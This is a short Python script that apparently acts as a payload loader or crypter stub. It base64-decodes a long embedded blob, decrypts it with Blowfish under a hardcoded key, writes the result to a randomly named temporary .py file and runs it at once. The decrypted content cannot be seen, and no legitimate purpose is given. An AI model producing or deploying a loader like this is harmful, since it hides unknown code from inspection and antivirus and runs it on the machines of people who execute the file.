
import base64
from Crypto.Cipher import Blowfish
from Crypto.Util.Padding import unpad
import os
import sys
import tempfile
import subprocess

key = b'DefaultBlowfishKey123'

def main():
    encoded = """xAdcxnH3e9BYniSO6hFcOfuI0XsOMwyiqho6tmwTToweRJN76F5y5EfMz6UJpB3JmYABTw1p1Capv0xGmQrGwV+WfbrA1BXHlW6TywW6bBPVRHnrgLkd/nRK/3PA9pZ+Or+YSB24stystjLU2syWrzfmG3QcS7+U+wsIiFUchY1WX5yqZKAn40EO0Qfwro4GPYHkhOMoAoB/GDX4EGwEBprkasXgIOA8yez5lOM86IORfzTk5xe9q0jx60VJu7yul74Wr1GmcqPNxKEHfrkX9UuCHJsnwqtDw/mWp5ttsKBp41PjF3ZlxIWJzJhoLo9ykCC7XTrNRqUxZGOgCmBNF/3koazexhUttmn88nfv7BKapVWTGmeThKqltlowqzttrMTnGaiDMFGHo3ij+5WilYJjPUsDuUoqZE92M8SPbPQsEALkpvlqggI+P1amaOYbcixOeujMuu3W0897Jnb1ReKYkhuNEzug2KldKYq0fZKIv/L8nxSk+/6jI/Rs29YgCRYitZACvgx6mDxyPF/2IWSZGEQp3Dv1RIDsvcXpuDCzmz/GSmfRgY2d4KHYl5TmTsi+yJVi1OGn6/Bm2Rh7/7UVKcJOmtOvhf/gyOcJSZ6Wgoj6gwrdfo0KRkQ6uFZlTn4AtTef9wbVXxa+jyiv4w3EtLF9MBpohyUF8cEzIAXtSNt60+xycMb2LNl1kgINqyUr1MWhkhxHmpi4oxVosjngrEBpSezmp7UuWBKpSP/YGr3o70IgK1Fh9IICZxn5jmiquFiiSsN7W7mvLpk1qc6CmtcpBDBIKOsyV+sSFx45f7Wng3Fv6WSEkleqLTL+XTVyeWpY+XFo7y2lM0Mm6Qijsk0ZSCDpxYcVfw/dpQK0HTF6axEURMb6j1TjywQJc4jWVmCj+3vP9uSzAZn1dnq6Y9vKFNsXq4sqszTQepR8pOxpUdRkX6RXgP3Mw1iazi6yG/7DQYqJKsW76CaryYD48TNXZGQVQhcEsJo7vRPmBCZcMNDQva4xDB2fae/6fB4KWFOhhp7DZadlHgBwRyi0u9cTz9ByztwS19XiH2wFZEzB7yLv3g=="""
    encrypted = base64.b64decode(encoded)
    iv = encrypted[:8]
    cipher = Blowfish.new(key, Blowfish.MODE_CBC, iv=iv)
    decrypted = unpad(cipher.decrypt(encrypted[8:]), Blowfish.block_size)

    temp_dir = tempfile.gettempdir()
    # Use a unique temporary file name to avoid conflicts
    temp_file_path = os.path.join(temp_dir, os.urandom(8).hex() + '.' + 'py')

    with open(temp_file_path, 'wb') as f:
        f.write(decrypted)

    print(f"[*] Executing {temp_file_path}")

    try:
        # Use platform-specific methods to open/execute the file
        if 'py'.lower() == 'py':
            # Execute Python scripts with the Python interpreter
            subprocess.Popen([sys.executable, temp_file_path])
        elif sys.platform.startswith('win'):
            # On Windows, use os.startfile for general files
            os.startfile(temp_file_path)
        elif sys.platform.startswith('linux'):
            # On Linux, use xdg-open for general files
            subprocess.Popen(['xdg-open', temp_file_path])
        elif sys.platform.startswith('darwin'):
            # On macOS, use 'open' for general files
            subprocess.Popen(['open', temp_file_path])
        else:
            # Fallback for other OS or executable files
            os.chmod(temp_file_path, 0o755)
            subprocess.Popen([temp_file_path])
    except Exception as e:
        print(f"[!] Error executing file: {e}")
    finally:
        # The temporary file is not deleted immediately because the child process is still using it.
        # The OS will handle the cleanup of temporary files over time.
        pass

if __name__ == "__main__":
    main()
